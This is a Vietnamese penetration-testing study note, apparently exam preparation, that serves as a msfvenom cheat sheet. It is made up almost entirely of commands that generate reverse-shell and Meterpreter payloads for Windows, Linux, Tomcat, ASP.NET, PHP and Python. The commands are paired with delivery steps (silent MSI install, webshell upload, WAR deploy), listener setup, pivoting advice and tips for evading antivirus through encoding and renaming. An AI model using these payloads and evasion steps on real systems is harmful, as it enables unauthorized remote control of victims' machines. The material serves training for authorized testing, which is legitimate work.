# 19. MSFVENOM - BUILD PAYLOAD KHAI THÁC

> Mục tiêu: tạo nhanh reverse shell / webshell / DLL / MSI / WAR / ELF cho từng tình huống.
> Tất cả chạy offline trên Kali. Script tự động: `scripts/gen_payloads.sh`.

## 1. Lệnh cơ bản

```bash
msfvenom -l payloads | grep <keyword>
msfvenom -l formats | head -50
msfvenom -l encoders | head -50

msfvenom -p <PAYLOAD> LHOST=<LHOST> LPORT=<LPORT> -f <FORMAT> -o <FILE>
```

- `LHOST`: IP mà target gọi về (Kali / IP tun Ligolo / IP pivot).
- `LPORT`: port listener.
- `-f`: exe, dll, msi, exe-service, ps1, hta-psh, vbs, aspx, war, jsp, elf, raw, base64...
- `-e`: encoder (ví dụ `x64/xor_dynamic`), `-i`: số lần encode.
- `-b`: bad chars (ví dụ `'\x00\x0a\x0d'`).
- `-a x64 --platform windows` nếu cần chỉ rõ.

## 2. Script sinh nhanh

```bash
source /home/kali/OnThi_2026/env.sh
/home/kali/OnThi_2026/scripts/gen_payloads.sh <LHOST> <LPORT>
# output: /home/kali/OnThi_2026/payloads/
```

Script tạo: `win_shell.exe/.dll/.msi/.ps1/.hta/.vbs/.aspx`, `win_shell_service.exe`, `win_shell_encoded.exe`, `win_meterpreter*.exe/.dll`, `linux_shell.elf`, `linux_meterpreter.elf`, `linux_reverse_bash.sh`, `tomcat_shell.war`, `jsp_shell.jsp`, `php_reverse.php`, `python_reverse.py`.

## 3. Windows

### 3.1 EXE reverse shell (stageless)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o win_shell.exe
```

### 3.2 DLL cho DLL hijacking

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
```

- Nếu service gọi export cụ thể, dùng C template + mingw (xem `04_WINDOWS_PRIVESC.md`), không dùng DLL msfvenom.
- Kiểm tra: `file evil.dll` -> `PE32+ ... x86-64`.

### 3.3 Service binary (thay binary service)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe-service -o svc.exe
```

### 3.4 MSI (AlwaysInstallElevated)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o evil.msi
```

```cmd
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```

### 3.5 PowerShell / HTA / VBS / ASPX

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f ps1 -o shell.ps1
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f hta-psh -o shell.hta
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f vbs -o shell.vbs
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f aspx -o shell.aspx
```

- `.aspx`: upload lên IIS/ASP.NET webroot.
- `.ps1`: chạy `powershell -ep bypass -File shell.ps1`.
- `.hta`: `mshta.exe shell.hta`.
- `.vbs`: `cscript //nologo shell.vbs`.

### 3.6 Meterpreter

```bash
# staged
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o m.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o m.dll

# stageless
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o m_stageless.exe

# HTTPS
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<LHOST> LPORT=<LPORT> -f exe -o m_https.exe
```

### 3.7 Encoder / né AV cơ bản

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> \
  -e x64/xor_dynamic -i 3 -f exe -o win_shell_encoded.exe
```

- Không đảm bảo bypass Defender; thử nhiều encoder hoặc dùng custom C.
- Có thể dùng `-f raw` rồi nhúng vào loader.

## 4. Linux

### 4.1 ELF

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o linux_shell.elf
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o linux_meterpreter.elf
chmod +x linux_shell.elf
```

### 4.2 Bash / Python

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=<LHOST> LPORT=<LPORT> -f raw -o rev.sh
msfvenom -p python/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o rev.py
```

## 5. Web / Java / PHP

### 5.1 Tomcat WAR

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f war -o shell.war
```

- Deploy qua Tomcat Manager (`/manager/html`) hoặc copy vào `webapps/`.
- Truy cập `http://<IP>:8080/shell/`.

### 5.2 JSP

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.jsp
```

### 5.3 PHP webshell

```bash
msfvenom -p php/reverse_php LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.php
```

- Upload lên webroot; truy cập `http://<IP>/shell.php`.

### 5.4 Python

```bash
msfvenom -p python/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.py
```

## 6. Listener / handler

### 6.1 nc (shell thường)

```bash
nc -lvnp <LPORT>
# hoặc
rlwrap nc -lvnp <LPORT>
```

### 6.2 msfconsole multi/handler

```bash
msfconsole -q
```

```text
use exploit/multi/handler
set PAYLOAD windows/x64/shell_reverse_tcp
set LHOST <LHOST>
set LPORT <LPORT>
set ExitOnSession false
exploit -j
```

Với meterpreter:

```text
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit -j
```

Với Linux:

```text
set PAYLOAD linux/x64/shell_reverse_tcp
```

Với Java:

```text
set PAYLOAD java/jsp_shell_reverse_tcp
```

### 6.3 Một dòng

```bash
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/shell_reverse_tcp; set LHOST <LHOST>; set LPORT <LPORT>; set ExitOnSession false; exploit -j"
```

## 7. Chọn payload theo tình huống

| Tình huống | Payload / format |
|---|---|
| Windows thay binary service | `windows/x64/shell_reverse_tcp` + `-f exe-service` |
| Windows DLL hijack | `windows/x64/shell_reverse_tcp` + `-f dll` (hoặc custom C) |
| Windows AlwaysInstallElevated | `-f msi` |
| Windows PowerShell | `-f ps1` |
| Windows HTA | `-f hta-psh` |
| IIS/ASP.NET webshell | `-f aspx` |
| Tomcat Manager | `java/jsp_shell_reverse_tcp` + `-f war` |
| PHP webshell | `php/reverse_php` + `-f raw` |
| Linux ELF | `linux/x64/shell_reverse_tcp` + `-f elf` |
| Linux bash | `cmd/unix/reverse_bash` + `-f raw` |
| Python | `python/meterpreter/reverse_tcp` + `-f raw` |
| Meterpreter | `windows/x64/meterpreter/reverse_tcp` / `reverse_https` |

## 8. Lưu ý LHOST/LPORT qua pivot

- Target gọi trực tiếp Kali: `LHOST=<KALI_IP>`.
- Qua Ligolo: `LHOST=<LIGOLO_TUN_IP>` (nếu target route được) hoặc `LHOST=<PIVOT_IP>` + `listener_add`.
- Qua Chisel/SSH: `LHOST=<PIVOT_IP>` + listener trên pivot (Chisel local forward/SSH `-R`/socat).
- Luôn mở listener trước khi chạy payload.
- Kiểm tra `ip a` để chọn đúng IP.

## 9. Kiểm tra & xử lý lỗi

```bash
file win_shell.exe
file evil.dll
file linux_shell.elf
strings win_shell.exe | grep -i <LHOST>
```

| Lỗi | Xử lý |
|---|---|
| Payload không kết nối | Sai LHOST/LPORT, firewall, target không route tới Kali |
| DLL không load | Thiếu export / sai kiến trúc / service không nạp DLL |
| MSI không chạy | AlwaysInstallElevated chưa bật; chạy đúng quyền |
| WAR không deploy | Sai Tomcat version, manager auth, đường dẫn |
| Shell chết ngay | Dùng `shell_reverse_tcp` (stageless) thay vì staged; kiểm tra handler |
| Defender xóa file | Encode, đổi tên, dùng C custom, hoặc dùng payload khác |

## 10. Ghi nhớ

- `windows/x64/shell_reverse_tcp`: stageless, handler `windows/x64/shell_reverse_tcp`.
- `windows/x64/meterpreter/reverse_tcp`: staged, handler `windows/x64/meterpreter/reverse_tcp`.
- `windows/x64/meterpreter_reverse_tcp`: stageless, handler `windows/x64/meterpreter_reverse_tcp`.
- `-f dll` của msfvenom chỉ có `DllMain`; nếu service cần export, dùng C template + `.def`.
- Luôn lưu payload vào `/home/kali/OnThi_2026/payloads/` và ghi lại LHOST/LPORT.
